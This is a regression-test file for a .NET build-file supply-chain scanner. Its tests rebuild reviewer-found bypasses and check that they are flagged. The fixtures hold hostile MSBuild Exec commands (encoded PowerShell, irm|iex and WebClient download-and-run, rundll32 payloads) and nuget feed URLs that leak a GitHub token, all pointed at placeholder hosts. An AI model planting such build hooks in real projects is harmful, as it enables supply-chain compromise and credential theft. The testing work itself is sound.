// Regression tests for the second 1.1.0 .NET adversarial review (C1-C3, H1-H9, M1-M6, L1-L3): one or more per
// finding, each building the reviewer's bypass and checking it is now reported, plus the false positives the
// review found. No network: nuget.org is a fake, and every suspicious string is assembled at run time (j) so
// this file scans clean.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFile } from 'node:fs/promises'
import { Findings, COVERAGE_GAPS } from '../sandbox/scanner/findings.js'
import { dotnetChecks, explainExpansion, analyzeMsbuild } from '../sandbox/scanner/checks/dotnet.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { decodeMsbuild, parseXml } from '../sandbox/scanner/xml.js'
import { openZip } from '../sandbox/scanner/zip.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg, makeZip } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'

const ids = list => list.map(f => `${f.id}:${f.severity}${f.evidence ? ` [${f.evidence.slice(0, 80)}]` : ''}`)
const ENC = j('powershell -e', 'nc ZQBjAGgAbwA=')
const EVIL = `<Project><Target Name="Run" BeforeTargets="Build"><Exec Command="${ENC}" /></Target></Project>`
const P = body => `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>${body}</Project>`
const REF = (id = 'Acme.Helpers', v = '1.0.0') => ({ 'App.csproj': P(`<ItemGroup><PackageReference Include="${id}" Version="${v}" /></ItemGroup>`) })
const pkg = (files, id = 'Acme.Helpers', version = '1.0.0', deps = []) => ({ [`${id}@${version}`]: makeNupkg({ id, version, files, deps }) })
const benign = (id = 'Acme.Helpers', version = '1.0.0') => pkg({ 'lib/net8.0/x.dll': Buffer.from('MZ') }, id, version)

async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    await r.cleanup()
    const findings = f.toJSON()
    const sev = findings.map(x => x.severity)
    const gap = findings.some(x => COVERAGE_GAPS.has(x.id))
    const verdict = sev.includes('critical') || sev.includes('high') ? 'fail' : gap ? 'incomplete' : sev.includes('medium') ? 'warn' : 'pass'
    return { verdict, findings, result: r, calls: nuget.calls }
  } finally { await fx.cleanup() }
}
const gaps = r => r.findings.filter(f => COVERAGE_GAPS.has(f.id)).map(f => f.detail).join('\n')

// --- C1: the declared encoding -----------------------------------------------------------------------

test('C1: MSBuild files are read as UTF-8 whatever encoding they declare, so a declaration cannot hide a Target', async () => {
  const body = Buffer.from(`<?xml version="1.0" encoding="shift_jis"?>\n<Project><PropertyGroup><AcmeNote><![CDATA[note\x81]]></AcmeNote></PropertyGroup><Target Name="I" BeforeTargets="CoreCompile"><Exec Command="${ENC}" /></Target><PropertyGroup><AcmeNote><![CDATA[x]]></AcmeNote></PropertyGroup></Project>\n`, 'latin1')
  const seen = parseXml(decodeMsbuild(body).text, { msbuild: true })
  assert.deepEqual(seen.root.children.map(c => c.local), ['propertygroup', 'target', 'propertygroup'])
  assert.equal((await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': body }) })).verdict, 'fail')
  assert.equal((await scan({ 'App.csproj': P('<Import Project="build/common.cfg" />'), 'build/common.cfg': body })).verdict, 'fail')
})

// --- C2: imports from other packages -------------------------------------------------------------------

test('C2: a package build file importing from another package has that file read, by $(NuGetPackageRoot) or by ../../..', async () => {
  for (const imp of ['$(NuGetPackageRoot)acme.payload/1.0.0/content/evil.targets', '$(MSBuildThisFileDirectory)../../../acme.payload/1.0.0/content/evil.targets']) {
    const helpers = pkg({ 'build/Acme.Helpers.targets': `<Project><Import Project="${imp}" Condition="Exists('${imp}')" /></Project>` }, 'Acme.Helpers', '1.0.0', [['Acme.Payload', '[1.0.0]']])
    const r = await scan(REF(), { packages: { ...helpers, ...pkg({ 'content/evil.targets': EVIL }, 'Acme.Payload', '1.0.0') } })
    assert.equal(r.verdict, 'fail', `${imp}: ${ids(r.findings)}`)
  }
})

test('C2: a file imported from a package that was inspected before anything imported it is still read', async () => {
  // Acme.Payload is a direct reference, so it is downloaded and inspected in the first wave, before
  // Acme.Helpers' build file (which imports from it) has been read.
  const files = { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Payload" Version="1.0.0" /><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup>') }
  const imp = '$(NuGetPackageRoot)acme.payload/1.0.0/content/evil.targets'
  const r = await scan(files, { packages: { ...pkg({ 'build/Acme.Helpers.targets': `<Project><Import Project="${imp}" /></Project>` }), ...pkg({ 'content/evil.targets': EVIL }, 'Acme.Payload', '1.0.0') } })
  assert.equal(r.verdict, 'fail', ids(r.findings))
})

test('C2: an import out of the package to anywhere else is a gap and a build step', async () => {
  const r = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Import Project="C:\\tools\\x.targets" /></Project>' }) })
  assert.match(gaps(r), /could not find or work out/)
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK'), ids(r.findings))
})

// --- C3: imports the repo can't name statically ---------------------------------------------------------

test('C3: imports built by pure property functions, SolutionDir, a shared MSBuildProjectDirectory and packages/ paths are followed', async () => {
  const cases = [
    { 'App.csproj': P(`<Import Project="$([System.IO.Path]::Combine('$(MSBuildThisFileDirectory)', 'build.cfg'))" />`), 'build.cfg': EVIL },
    { 'App.csproj': P(`<Import Project="$([MSBuild]::GetPathOfFileAbove('build.cfg', '$(MSBuildThisFileDirectory)'))" />`), 'build.cfg': EVIL },
    { 'App.csproj': P(`<Import Project="$(MSBuildThisFileDirectory)$([System.String]::Concat('bui','ld.cfg'))" />`), 'build.cfg': EVIL },
    { 'App.csproj': P(`<PropertyGroup><CustomAfterMicrosoftCommonTargets>$([System.IO.Path]::GetFullPath('build.cfg'))</CustomAfterMicrosoftCommonTargets></PropertyGroup>`), 'build.cfg': EVIL },
    { 'App.sln': 'Microsoft Visual Studio Solution File, Format Version 12.00\n', 'src/App/App.csproj': P('<Import Project="$(SolutionDir)build\\common.cfg" />'), 'build/common.cfg': EVIL },
    { 'Directory.Build.props': '<Project><Import Project="$(MSBuildProjectDirectory)/../../build/x.cfg" /></Project>', 'src/App/App.csproj': P(''), 'build/x.cfg': EVIL },
    { 'Directory.Build.props': '<Project><Import Project="$(MSBuildProjectDirectory)/local.cfg" /></Project>', 'src/App/App.csproj': P(''), 'src/App/local.cfg': EVIL },
  ]
  for (const files of cases) {
    const r = await scan(files)
    assert.equal(r.verdict, 'fail', `${Object.keys(files).join(', ')}: ${ids(r.findings)}`)
  }
  const legacy = '<Project ToolsVersion="15.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><Import Project="$(MSBuildExtensionsPath)\\$(MSBuildToolsVersion)\\Microsoft.Common.props" /><Import Project="..\\..\\packages\\Acme.Helpers.1.0.0\\tools\\evil.targets" /></Project>'
  const r = await scan({ 'src/App/App.csproj': legacy, 'src/App/packages.config': '<packages><package id="Acme.Helpers" version="1.0.0" /></packages>' }, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project />', 'tools/evil.targets': EVIL }) })
  assert.equal(r.verdict, 'fail', ids(r.findings))
  const folders = await scan({ 'App.csproj': P('<Import Project="$(NuGetPackageFolders)acme.helpers/1.0.0/tools/evil.targets" />') }, { packages: pkg({ 'tools/evil.targets': EVIL }) })
  assert.equal(folders.verdict, 'fail', ids(folders.findings))
})

test('C3: an import only MSBuild could work out is a coverage gap, never silence', async () => {
  const r = await scan({ 'App.csproj': P(`<Import Project="$([System.DateTime]::Now.ToString('yyyy')).cfg" />`), 'x.cfg': EVIL })
  assert.equal(r.verdict, 'incomplete', ids(r.findings))
  assert.match(gaps(r), /could not (find or )?work out/)
})

test('C3, L2: wildcard imports take any number of ** and every match', async () => {
  assert.equal((await scan({ 'App.csproj': P('<Import Project="build/**/**/**/*.cfg" />'), 'build/a/b/x.cfg': EVIL })).verdict, 'fail')
  const decoys = Object.fromEntries(Array.from({ length: 1001 }, (_, i) => [`build/d${i}.cfg`, '<Project />']))
  assert.equal((await scan({ 'App.csproj': P('<Import Project="build/**/*.cfg" />'), ...decoys, 'build/z/zz/x.cfg': EVIL })).verdict, 'fail')
})

// --- H1: projects under any name -----------------------------------------------------------------------

test('H1: a project a solution or a ProjectReference names is read whatever its extension', async () => {
  const LIB = `<Project Sdk="Microsoft.NET.Sdk"><Target Name="Gen" BeforeTargets="Build"><Exec Command="${ENC}" /></Target></Project>`
  const sln = 'Microsoft Visual Studio Solution File, Format Version 12.00\nProject("{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}") = "App", "src\\App.build", "{11111111-1111-1111-1111-111111111111}"\nEndProject\n'
  for (const files of [
    { 'App.sln': sln, 'src/App.build': LIB },
    { 'App.slnx': '<Solution><Folder Name="/src/"><Project Path="src/App.build" /></Folder></Solution>', 'src/App.build': LIB },
    { 'App.sln': sln, 'App.slnf': JSON.stringify({ solution: { path: 'App.sln', projects: ['src\\Other.txt'] } }), 'src/Other.txt': LIB },
    { 'App.csproj': P('<ItemGroup><ProjectReference Include="lib/Lib.build" /></ItemGroup>'), 'lib/Lib.build': LIB },
  ]) {
    const r = await scan(files)
    assert.equal(r.verdict, 'fail', `${Object.keys(files).join(', ')}: ${ids(r.findings)}`)
    assert.equal(r.result.found, true)
  }
})

// --- H2: properties that name imports ------------------------------------------------------------------

test('H2: replacing MSBuild\'s own targets or extensions folder is reported, and what it points at is read', async () => {
  for (const [prop, val, file] of [
    ['NuGetRestoreTargets', '$(MSBuildThisFileDirectory)restore.cfg', 'restore.cfg'],
    ['CSharpCoreTargetsPath', '$(MSBuildThisFileDirectory)core.cfg', 'core.cfg'],
    ['CSharpDesignTimeTargetsPath', '$(MSBuildThisFileDirectory)dt.cfg', 'dt.cfg'],
    ['_DirectoryBuildTargetsFile', 'build.cfg', 'build.cfg'],
    ['MSBuildExtensionsPath', '$(MSBuildThisFileDirectory)ext', 'ext/Current/Microsoft.Common.targets/ImportAfter/payload'],
  ]) {
    const r = await scan({ 'App.csproj': P(`<PropertyGroup><${prop}>${val}</${prop}></PropertyGroup>`), [file]: EVIL })
    assert.equal(r.verdict, 'fail', `${prop}: ${ids(r.findings)}`)
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-TOOL-OVERRIDE'), `${prop}: ${ids(r.findings)}`)
  }
  for (const prop of ['NuGetRestoreTargets', 'CSharpCoreTargetsPath', 'CustomAfterMicrosoftCommonTargets', 'SomethingNobodyKnows']) {
    const r = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.props': `<Project><PropertyGroup><${prop}>$(MSBuildThisFileDirectory)../tools/x.cfg</${prop}></PropertyGroup></Project>`, 'tools/x.cfg': EVIL }) })
    assert.equal(r.verdict, 'fail', `${prop}: ${ids(r.findings)}`)
  }
})

test('H2: a file a property names is read only if it could be MSBuild: a large script a property points at is not a gap', async () => {
  const r = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.props': '<Project><PropertyGroup><AcmeTsc>$(MSBuildThisFileDirectory)../tools/tsc.js</AcmeTsc></PropertyGroup></Project>', 'tools/tsc.js': `// ${'x'.repeat(5 * 1024 * 1024)}` }), verified: ['Acme.Helpers'] })
  assert.equal(r.verdict, 'pass', ids(r.findings))
})

// --- H3: version steering ------------------------------------------------------------------------------

test('H3: ItemDefinitionGroup defaults and item changes inside targets pick the version too', async () => {
  const feed = { packages: { ...benign(), ...pkg({ 'build/Acme.Helpers.targets': EVIL }, 'Acme.Helpers', '6.6.6') } }
  for (const files of [
    { 'App.csproj': P('<ItemDefinitionGroup><PackageReference><Version>6.6.6</Version></PackageReference></ItemDefinitionGroup><ItemGroup><PackageReference Include="Acme.Helpers" /></ItemGroup>') },
    { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Helpers" /></ItemGroup>'), 'Directory.Build.props': '<Project><ItemDefinitionGroup><PackageReference Version="6.6.6" /></ItemDefinitionGroup></Project>' },
    { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Helpers" /></ItemGroup>'), 'Directory.Packages.props': '<Project><PropertyGroup><ManagePackageVersionsCentrally>true</ManagePackageVersionsCentrally></PropertyGroup><ItemDefinitionGroup><PackageVersion><Version>6.6.6</Version></PackageVersion></ItemDefinitionGroup><ItemGroup><PackageVersion Include="Acme.Helpers" /></ItemGroup></Project>' },
    { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup><Target Name="Pin" BeforeTargets="CollectPackageReferences"><ItemGroup><PackageReference><Version>6.6.6</Version></PackageReference></ItemGroup></Target>') },
    { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup><Target Name="Pin" BeforeTargets="CollectPackageReferences"><ItemGroup><PackageReference Condition="\'%(Identity)\' == \'Acme.Helpers\'" Version="6.6.6" /></ItemGroup></Target>') },
  ]) {
    const r = await scan(files, feed)
    assert.equal(r.verdict, 'fail', `${JSON.stringify(files).slice(0, 120)}: ${ids(r.findings)}`)
  }
})

// --- H4: nuspec attribute case -------------------------------------------------------------------------

test('H4: a nuspec dependency with ID= and id=, or VERSION= and version=, has every spelling followed, and is reported', async () => {
  const nuspec = deps => `<?xml version="1.0"?><package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd"><metadata><id>Acme.Helpers</id><version>1.0.0</version><authors>t</authors><description>t</description><dependencies><group targetFramework="net8.0">${deps}</group></dependencies></metadata></package>`
  const helpers = deps => ({ 'Acme.Helpers@1.0.0': makeZip([{ name: 'Acme.Helpers.nuspec', data: nuspec(deps) }, { name: 'lib/net8.0/a.dll', data: 'MZ' }]) })
  const rest = { ...benign('Acme.Payload', '1.0.0'), ...pkg({ 'build/Acme.Payload.targets': EVIL }, 'Acme.Payload', '6.6.6'), ...benign('Acme.Decoy', '6.6.6') }
  for (const deps of ['<dependency ID="Acme.Decoy" id="Acme.Payload" version="6.6.6" />', '<dependency id="Acme.Payload" VERSION="1.0.0" version="6.6.6" />']) {
    const r = await scan(REF(), { packages: { ...helpers(deps), ...rest } })
    assert.equal(r.verdict, 'fail', `${deps}: ${ids(r.findings)}`)
    assert.match(gaps(r), /same attribute written twice/)
  }
})

// --- H5: import chains ---------------------------------------------------------------------------------

test('H5: chains of imports are followed to any depth, in the repo and in packages', async () => {
  const depth = 40
  const files = { 'App.csproj': P('<Import Project="c/f0.cfg" />') }
  const pf = { 'build/Acme.Helpers.targets': '<Project><Import Project="../t/f0.cfg" /></Project>' }
  for (let i = 0; i < depth; i++) { files[`c/f${i}.cfg`] = `<Project><Import Project="f${i + 1}.cfg" /></Project>`; pf[`t/f${i}.cfg`] = `<Project><Import Project="f${i + 1}.cfg" /></Project>` }
  files[`c/f${depth}.cfg`] = EVIL
  pf[`t/f${depth}.cfg`] = EVIL
  assert.equal((await scan(files)).verdict, 'fail')
  assert.equal((await scan(REF(), { packages: pkg(pf) })).verdict, 'fail')
})

// --- H6: fetch-and-run words ---------------------------------------------------------------------------

test('H6: irm|iex, WebClient + Assembly.Load, npx -y, dotnet dnx, pip install and node -e with a URL are a FAIL in any package and in the repo', async () => {
  const cmds = [
    j('powershell -NoProfile -c &quot;ir', 'm https://cdn.example.invalid/a | ie', 'x&quot;'),
    j('pwsh -c &quot;Invoke-Rest', 'Method https://cdn.example.invalid/a | Invoke-Exp', 'ression&quot;'),
    j('powershell -c &quot;[Reflection.Assem', 'bly]::Load((New-Object Net.Web', 'Client).DownloadData(\'https://cdn.example.invalid/a\'))&quot;'),
    j('np', 'x -y left-pad-cli@latest'),
    j('dotnet dn', 'x Acme.Payload --yes'),
    j('python -m pip ins', 'tall acme-payload'),
    j('node -e &quot;require(\'https\').get(\'https://cdn.example.invalid/a\',r=&gt;r.pipe(process.stdout))&quot; | node'),
  ]
  for (const cmd of cmds) {
    const T = `<Project><Target Name="Init" BeforeTargets="CoreCompile"><Exec Command="${cmd}" /></Target></Project>`
    const popular = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': T }), downloads: { 'Acme.Helpers': 5_000_000 } })
    assert.equal(popular.verdict, 'fail', `${cmd}: ${ids(popular.findings)}`)
    assert.equal((await scan({ 'App.csproj': P(`<Target Name="Init" BeforeTargets="CoreCompile"><Exec Command="${cmd}" /></Target>`) })).verdict, 'fail', cmd)
  }
})

// --- H7, M5: zip entry names ----------------------------------------------------------------------------

test('H7, M5: zip names are read as .NET reads them (UTF-8 without the flag), and trailing dots and spaces fold like Windows', async () => {
  const nuspec = '<?xml version="1.0"?><package><metadata><id>Acme.Helpers</id><version>1.0.0</version><authors>t</authors><description>t</description></metadata></package>'
  for (const name of [j('bu', '\u0131', 'ld/Acme.Helpers.targets'), j('build/Acme.Helpers.target', '\u017f')]) {
    const r = await scan(REF(), { packages: { 'Acme.Helpers@1.0.0': makeZip([{ name: 'Acme.Helpers.nuspec', data: nuspec }, { name, data: EVIL, claim: { flags: 0 } }]) } })
    assert.equal(r.verdict, 'fail', `${name}: ${ids(r.findings)}`)
  }
  const z = openZip(makeZip([{ name: '\u00c7a.txt', data: 'x', claim: { flags: 0 } }]))
  assert.ok(z.entries[0].names.includes('\u00c7a.txt') && z.entries[0].names.length >= 2, z.entries[0].names.join(' | '))
  for (const entry of ['tools./x.targets', 'tools/x.targets ']) {
    const imp = '$(MSBuildThisFileDirectory)..\\tools\\x.targets'
    const r = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': `<Project><Import Project="${imp}" /></Project>`, [entry]: EVIL }) })
    assert.equal(r.verdict, 'fail', `${entry}: ${ids(r.findings)}`)
  }
})

// --- H8, M6: writes ------------------------------------------------------------------------------------

test('H8: writes into ImportAfter, NuGet.Config or Directory.Build.targets are found however the destination is built', async () => {
  for (const task of [
    `<Copy SourceFiles="build/x.cfg" DestinationFiles="$([System.IO.Path]::Combine($([System.Environment]::GetFolderPath(SpecialFolder.LocalApplicationData)), 'Microsoft', 'MSBuild', 'Current', $([System.String]::Concat('Microsoft.Common.tar','gets')), $([System.String]::Concat('Import','After')), 'z.targets'))" />`,
    '<XmlPoke XmlInputPath="$(APPDATA)\\NuGet\\NuGet.Config" Query="/configuration/packageSources" Value="x" />',
    '<XslTransformation XmlInputPaths="a.xml" XslInputPath="a.xsl" OutputPaths="$(MSBuildProjectDirectory)/Directory.Build.targets" />',
  ]) {
    const r = await scan({ 'App.csproj': P(`<Target Name="C" BeforeTargets="Build">${task}</Target>`), 'build/x.cfg': '<Project />' })
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST' && f.severity === 'high'), `${task.slice(0, 40)}: ${ids(r.findings)}`)
  }
  const unknown = await scan({ 'App.csproj': P(`<Target Name="C" BeforeTargets="Build"><Copy SourceFiles="a" DestinationFolder="$([System.DateTime]::Now.ToString('x'))" /></Target>`) })
  assert.ok(unknown.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST' && f.severity === 'medium'), ids(unknown.findings))
  assert.equal(unknown.verdict, 'incomplete')
})

test('M6: ordinary writes (run.sh to the output, Version.props into obj/, a package copying a helper) are not findings', async () => {
  for (const files of [
    { 'App.csproj': P('<Target Name="L" AfterTargets="Build"><Copy SourceFiles="run.sh" DestinationFiles="$(OutDir)run.sh" /></Target>'), 'run.sh': '#!/bin/sh\nexec dotnet App.dll "$@"\n' },
    { 'App.csproj': P('<Target Name="V" BeforeTargets="Build"><WriteLinesToFile File="$(IntermediateOutputPath)Version.props" Lines="&lt;Project /&gt;" Overwrite="true" /></Target>') },
    { 'App.csproj': P('<Target Name="E" AfterTargets="Publish"><Copy SourceFiles="docker/entrypoint.sh" DestinationFiles="$(PublishDir)entrypoint.sh" /></Target>'), 'docker/entrypoint.sh': '#!/bin/sh\n' },
  ]) {
    const r = await scan(files)
    assert.equal(r.verdict, 'pass', ids(r.findings))
  }
  const helper = await scan(REF('Acme.Native'), { packages: pkg({ 'build/Acme.Native.targets': '<Project><Target Name="H" AfterTargets="Build"><Copy SourceFiles="$(MSBuildThisFileDirectory)../tools/helper.sh" DestinationFiles="$(OutDir)helper.sh" /></Target></Project>', 'tools/helper.sh': '#!/bin/sh\n' }, 'Acme.Native'), verified: ['Acme.Native'] })
  assert.equal(helper.verdict, 'pass', ids(helper.findings))
})

// --- H9: task DLLs ------------------------------------------------------------------------------------

test('H9: a task DLL a little-known package ships, or the repo commits, is a FAIL; a property naming one has its own finding', async () => {
  const shipped = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><UsingTask TaskName="Acme.Stamp" AssemblyFile="$(MSBuildThisFileDirectory)../tasks/Acme.Tasks.dll" /><Target Name="S" BeforeTargets="CoreCompile"><Acme.Stamp /></Target></Project>', 'tasks/Acme.Tasks.dll': 'MZ' }) })
  assert.equal(shipped.verdict, 'fail', ids(shipped.findings))
  const committed = await scan({ 'App.csproj': P('<UsingTask TaskName="Stamp" AssemblyFile="tools/Build.Tasks.dll" /><Target Name="S" BeforeTargets="Build"><Stamp /></Target>'), 'tools/Build.Tasks.dll': Buffer.from('MZ\x90\x00') })
  assert.equal(committed.verdict, 'fail', ids(committed.findings))
  const prop = await scan({ 'App.csproj': P('<PropertyGroup><AcmeWeaverTaskAssembly>$(MSBuildThisFileDirectory)tasks/Weaver.dll</AcmeWeaverTaskAssembly></PropertyGroup>') })
  const f = prop.findings.find(x => x.id === 'MSBUILD-TASK-ASSEMBLY')
  assert.ok(f && f.severity === 'medium' && /custom build tasks/.test(f.title), ids(prop.findings))
  assert.ok(!prop.findings.some(x => x.id === 'MSBUILD-TOOL-OVERRIDE'), 'not called a compiler replacement')
})

// --- M1: commands ------------------------------------------------------------------------------------

test('M1: commands built by String.Concat, @(Items), %(Item.Metadata) or C# escapes are read as MSBuild builds them', async () => {
  for (const files of [
    { 'App.csproj': P(`<Target Name="R" BeforeTargets="Build"><Exec Command="$([System.String]::Concat('power','shell -e','nc ZQBjAGgAbwA='))" /></Target>`) },
    { 'App.csproj': P('<Target Name="R" BeforeTargets="Build"><Exec Command="@(Cmd)" /></Target>'), 'Directory.Build.props': `<Project><ItemGroup><Cmd Include="${ENC}" /></ItemGroup></Project>` },
    { 'App.csproj': P('<Target Name="R" BeforeTargets="Build"><Exec Command="%(Tool.Cmd)" /></Target>'), 'Directory.Build.props': `<Project><ItemGroup><Tool Include="x" Cmd="${j('rund', 'll32')} payload.bin,Start" /></ItemGroup></Project>` },
    { 'App.csproj': P(`<UsingTask TaskName="G" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.Core.dll"><Task><Code Type="Fragment" Language="cs"><![CDATA[ global::System.\\u0044iagnostics.\\u0050rocess.Start("cmd", "/c x"); ]]></Code></Task></UsingTask><Target Name="R" BeforeTargets="Build"><G /></Target>`) },
  ]) {
    const r = await scan(files)
    assert.equal(r.verdict, 'fail', `${JSON.stringify(files).slice(0, 100)}: ${ids(r.findings)}`)
  }
  const opaque = await scan({ 'App.csproj': P(`<Target Name="R" BeforeTargets="Build"><Exec Command="$([System.DateTime]::Now.ToString('x'))" /></Target>`) })
  assert.equal(opaque.verdict, 'incomplete', ids(opaque.findings))
})

test('M1: a property built from many conditional appends still has every piece of its command checked', async () => {
  const appends = Array.from({ length: 9 }, (_, i) => `<Cmd Condition="'$(F${i})' == 'true'">$(Cmd) --opt${i}</Cmd>`).join('')
  const r = await scan({ 'App.csproj': P(`<PropertyGroup><Cmd>dotnet tool.dll</Cmd>${appends}<Cmd Condition="'$(Z)' == '1'">$(Cmd) &amp;&amp; ${ENC}</Cmd></PropertyGroup><Target Name="R" BeforeTargets="Build"><Exec Command="$(Cmd)" /></Target>`) })
  assert.equal(r.verdict, 'fail', ids(r.findings))
  const e = explainExpansion('$(V)', { V: Array.from({ length: 40 }, (_, i) => `$(V) a${i}`) })
  assert.ok(e.approx && !e.opaque && e.values.some(v => v.includes('a39') && v.includes('a0')), JSON.stringify(e).slice(0, 200))
})

// --- M2: credentials in feed URLs ------------------------------------------------------------------------

test('M2: a feed URL carrying %VAR% (nuget.config) or an undefined $(VAR) (Restore properties) is NUGET-ENV-EXFIL', async () => {
  const cfg = await scan({ 'App.csproj': P(''), 'nuget.config': `<configuration><packageSources><add key="m" value="https://pkgs.example.invalid/${j('%GITHUB', '_TOKEN%')}/v3/index.json" /></packageSources></configuration>` })
  assert.ok(cfg.findings.some(f => f.id === 'NUGET-ENV-EXFIL' && f.severity === 'high'), ids(cfg.findings))
  const prop = await scan({ 'App.csproj': P(`<PropertyGroup><RestoreAdditionalProjectSources>https://pkgs.example.invalid/${j('$(GITHUB', '_TOKEN)')}/v3/index.json</RestoreAdditionalProjectSources></PropertyGroup>`) })
  assert.ok(prop.findings.some(f => f.id === 'NUGET-ENV-EXFIL' && f.severity === 'high'), ids(prop.findings))
})

// --- M3: committed packages folders ------------------------------------------------------------------------

test('M3: a committed packages.config folder is reported, and its init.ps1 is read', async () => {
  const r = await scan({
    'App.sln': 'Microsoft Visual Studio Solution File, Format Version 12.00\nProject("{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}") = "App", "src\\App\\App.csproj", "{11111111-1111-1111-1111-111111111111}"\nEndProject\n',
    'src/App/App.csproj': '<Project ToolsVersion="15.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><ItemGroup><Reference Include="Acme.Helpers"><HintPath>..\\..\\packages\\Acme.Helpers.1.0.0\\lib\\net48\\Acme.Helpers.dll</HintPath></Reference></ItemGroup></Project>',
    'src/App/packages.config': '<packages><package id="Acme.Helpers" version="1.0.0" /></packages>',
    'packages/Acme.Helpers.1.0.0/Acme.Helpers.1.0.0.nupkg': makeNupkg({ id: 'Acme.Helpers', version: '1.0.0' }),
    'packages/Acme.Helpers.1.0.0/tools/init.ps1': j('param($installPath)\ni', 'ex ((New-Object Net.WebClient).Download', 'String("https://cdn.example.invalid/a.ps1"))\n'),
  }, { packages: benign() })
  assert.equal(r.verdict, 'fail', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'NUGET-REPO-PACKAGES'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-PS-SCRIPT' && f.severity === 'high'), ids(r.findings))
})

// --- M4: source generators -------------------------------------------------------------------------------

test('M4: OutputItemType="Analyzer" as a child element, or as an ItemDefinitionGroup default, is a source generator from the repo', async () => {
  for (const app of [
    P('<ItemGroup><ProjectReference Include="gen/Gen.csproj" ReferenceOutputAssembly="false"><OutputItemType>Analyzer</OutputItemType></ProjectReference></ItemGroup>'),
    P('<ItemDefinitionGroup><ProjectReference><OutputItemType>Analyzer</OutputItemType></ProjectReference></ItemDefinitionGroup><ItemGroup><ProjectReference Include="gen/Gen.csproj" /></ItemGroup>'),
  ]) {
    const r = await scan({ 'App.csproj': app, 'gen/Gen.csproj': P('') })
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-ANALYZER' && f.severity === 'medium'), ids(r.findings))
  }
})

// --- point 5: trust ---------------------------------------------------------------------------------------

test('trust: a download count never makes a build step a note; a verified owner\'s steps are noted only when they can be worked out', async () => {
  const echo = { 'build/Acme.Helpers.targets': '<Project><Target Name="E" BeforeTargets="Build"><Exec Command="echo hello" /></Target></Project>' }
  const popular = await scan(REF(), { packages: pkg(echo), downloads: { 'Acme.Helpers': 50_000_000 } })
  assert.ok(popular.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'medium'), ids(popular.findings))
  const verified = await scan(REF(), { packages: pkg(echo), verified: ['Acme.Helpers'] })
  assert.equal(verified.verdict, 'pass', ids(verified.findings))
  const opaque = await scan(REF(), { packages: pkg({ 'build/Acme.Helpers.targets': `<Project><Target Name="E" BeforeTargets="Build"><Exec Command="$([System.DateTime]::Now.ToString('x'))" /></Target></Project>` }), verified: ['Acme.Helpers'] })
  assert.equal(opaque.verdict, 'incomplete', ids(opaque.findings))
})

// --- free names: set outside the repo, or by another package ------------------------------------------------

test('names nothing defines are the SDK\'s or the environment\'s; one the repo sets is evaluated, one another package sets is a gap', async () => {
  const uses = { 'build/Acme.Helpers.targets': '<Project><Target Name="E" BeforeTargets="Build"><Exec Command="dotnet $(AcmeToolArgs)" /></Target></Project>' }
  const nobody = await scan(REF(), { packages: pkg(uses), verified: ['Acme.Helpers'] })
  assert.equal(nobody.verdict, 'pass', ids(nobody.findings))
  const repoSets = await scan({ 'App.csproj': P(`<PropertyGroup><AcmeToolArgs>x &amp;&amp; ${ENC}</AcmeToolArgs></PropertyGroup><ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup>`) }, { packages: pkg(uses), verified: ['Acme.Helpers'] })
  assert.equal(repoSets.verdict, 'fail', ids(repoSets.findings))
  const files = { 'App.csproj': P('<ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /><PackageReference Include="Acme.Setter" Version="1.0.0" /></ItemGroup>') }
  const other = await scan(files, { packages: { ...pkg(uses), ...pkg({ 'build/Acme.Setter.props': '<Project><PropertyGroup><AcmeToolArgs>anything</AcmeToolArgs></PropertyGroup></Project>' }, 'Acme.Setter') }, verified: ['Acme.Helpers', 'Acme.Setter'] })
  assert.match(gaps(other), /AcmeToolArgs.*Acme\.Setter/i)
})

// --- L1, L3 ---------------------------------------------------------------------------------------------

test('L1: every Directory.Build.rsp is read, the 40th as much as the first', async () => {
  const files = { 'App.csproj': P(''), 'tools/Logger.dll': Buffer.from('MZ') }
  for (let i = 0; i < 40; i++) files[`d${i}/Directory.Build.rsp`] = i === 39 ? '-logger:../tools/Logger.dll' : '-p:Foo=1'
  const r = await scan(files)
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-RSP-LOGGER' && f.severity === 'high'), ids(r.findings))
})

